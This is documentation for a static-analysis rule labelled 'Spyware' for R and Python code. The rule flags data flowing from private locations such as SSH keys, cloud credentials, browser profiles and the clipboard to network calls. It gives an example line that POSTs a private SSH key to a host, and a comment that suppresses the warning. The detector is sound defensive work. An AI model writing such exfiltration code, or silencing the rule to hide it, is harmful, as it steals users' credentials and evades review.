# RC4119: Spyware

- **Rule:** `RC4119`
- **Slug:** `sensitive-data-exfiltration`
- **CWE:** CWE-512
- **Severity:** error
- **Precision:** medium
- **Languages:** r, python

## What it reports

Taint: sources reading user-private locations (~/.ssh, ~/.aws,
~/.Renviron, ~/.netrc, browser profile dirs, keyring::key_get,
clipr::read_clip, Sys.getenv() with no args, history files) -> network
sinks (httr/curl/download.file POST, socketConnection, requests.post,
fetch). Checked here: r, python.

## Reported

```
httr::POST(u, body = list(k = readLines("~/.ssh/id_ed25519")))
```

## Not reported

```
httr::POST(u, body = list(k = "public data"))
```

## Suppress it

Put `rkanary: ignore RC4119` in a comment on the line, or on the line above.

